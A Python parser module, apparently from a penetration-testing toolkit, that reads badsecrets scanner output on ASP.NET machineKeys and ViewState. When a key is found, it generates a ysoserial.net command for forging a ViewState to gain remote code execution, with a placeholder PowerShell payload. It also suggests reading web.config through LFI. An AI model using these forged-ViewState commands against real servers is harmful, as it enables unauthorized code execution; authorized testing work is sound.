"""
Badsecrets (sortie console, -nc) : secrets connus et produits cryptographiques repérés.

Bloc « Known Secret Found! » :
    Detecting Module: ASPNET_Viewstate
    Product Type: ASP.NET Viewstate
    Product: Viewstate: /wEP… Generator: CA0B0334
    Secret Type: ASP.NET MachineKey
    Location: body
    Secret: validationKey: ABCD… validationAlgo: SHA1 encryptionKey: EF01… encryptionAlgo: AES
    Severity: CRITICAL
    Details: Mode [DOTNET45]

Une machineKey trouvée devient un résultat critique (avec la commande ysoserial.net
prête à copier) et un identifiant « machineKey » ; un ViewState signé sans clé connue
devient une piste (lire web.config, puis revenir ici).
"""

from __future__ import annotations

import json
import re
from pathlib import Path
from urllib.parse import urlsplit

from chocoscan.hashes import new_cred
from chocoscan.parsers import ParseResult
from chocoscan.workspace import Finding

FIELD_RE = re.compile(r"^(Detecting Module|Product Type|Product|Secret Type|Location|Secret|Severity|Details):\s*(.*)$", re.M)
SPLIT_RE = re.compile(r"(Known Secret Found!|Cryptographic Product Identified \(no vulnerability\))")
VK_RE = re.compile(r"validationKey:\s*(\S+)\s+validationAlgo:\s*(\S+)(?:\s+encryptionKey:\s*(\S+)\s+encryptionAlgo:\s*(\S+))?")
GEN_RE = re.compile(r"Generator:\s*([0-9A-F]{8})")
SEVERITIES = {"critical", "high", "medium", "low", "info"}


def job_url(base: Path) -> str:
    """URL passée à --url (lue dans la commande du job)."""
    try:
        argv = json.loads(Path(f"{base}.job.json").read_text(encoding="utf-8")).get("argv", [])
    except (OSError, ValueError, AttributeError):
        return ""
    for i, a in enumerate(argv[:-1]):
        if a in ("--url", "-u"):
            return str(argv[i + 1])
    return ""


def ysoserial_command(url: str, vk: str, valg: str, ekey: str, ealg: str, generator: str, mode: str) -> str:
    """Commande ysoserial.net pour forger un ViewState signé (la commande à exécuter reste à remplir)."""
    head = 'ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell -e <BASE64>"'
    if ekey or "45" in mode:
        path = urlsplit(url).path or "/default.aspx"
        cmd = f'{head} --path="{path}" --apppath="/" --validationalg="{valg}" --validationkey="{vk}"'
        if ekey:
            cmd += f' --decryptionalg="{ealg}" --decryptionkey="{ekey}"'
        return cmd
    return f'{head} --generator={generator or "<__VIEWSTATEGENERATOR>"} --validationalg="{valg}" --validationkey="{vk}"'


def parse(base: Path, console: str, state) -> ParseResult:
    res = ParseResult()
    url = job_url(base)
    host = (urlsplit(url).hostname or "") if url else ""
    parts = SPLIT_RE.split(console or "")
    for i in range(1, len(parts) - 1, 2):
        found = parts[i].startswith("Known")
        f = {k: v.strip() for k, v in FIELD_RE.findall(parts[i + 1])}
        product_type = f.get("Product Type", "") or f.get("Detecting Module", "jeton")
        if found:
            secret = f.get("Secret", "")
            sev = f.get("Severity", "").lower()
            detail = f"Secret : {secret}\nDétails : {f.get('Details', '')}\nEmplacement : {f.get('Location', '')}"
            m = VK_RE.search(secret)
            if m:
                vk, valg, ekey, ealg = m.group(1), m.group(2), m.group(3) or "", m.group(4) or ""
                gen = GEN_RE.search(f.get("Product", ""))
                cmd = ysoserial_command(url, vk, valg, ekey, ealg, gen.group(1) if gen else "", f.get("Details", ""))
                detail += f"\n\nViewState forgé (RCE par désérialisation), ysoserial.net :\n{cmd}"
                res.creds.append(new_cred(user="machineKey", secret=secret[:500], kind="autre",
                                          service=f"ASP.NET ({host or 'web'})", source="badsecrets",
                                          note="Forger un __VIEWSTATE avec ysoserial.net (voir le résultat badsecrets)"))
            res.findings.append(Finding(
                source="badsecrets", title=f"Secret connu : {product_type} ({f.get('Secret Type', 'clé')})",
                detail=detail[:2000], url=url, host=host, confidence="confirmé",
                severity=sev if sev in SEVERITIES else "high"))
        elif "viewstate" in product_type.lower():
            res.findings.append(Finding(
                source="badsecrets", title="ViewState ASP.NET signé (clé inconnue)", url=url, host=host,
                severity="info", confidence="à vérifier",
                detail=("Le __VIEWSTATE est protégé par une machineKey qui n'est pas dans la liste publique. "
                        "Si tu lis web.config (LFI, partage, sauvegarde), relance badsecrets avec la clé "
                        "ou forge directement le ViewState avec ysoserial.net.\n"
                        f"Produit : {f.get('Product', '')[:300]}")))
    return res
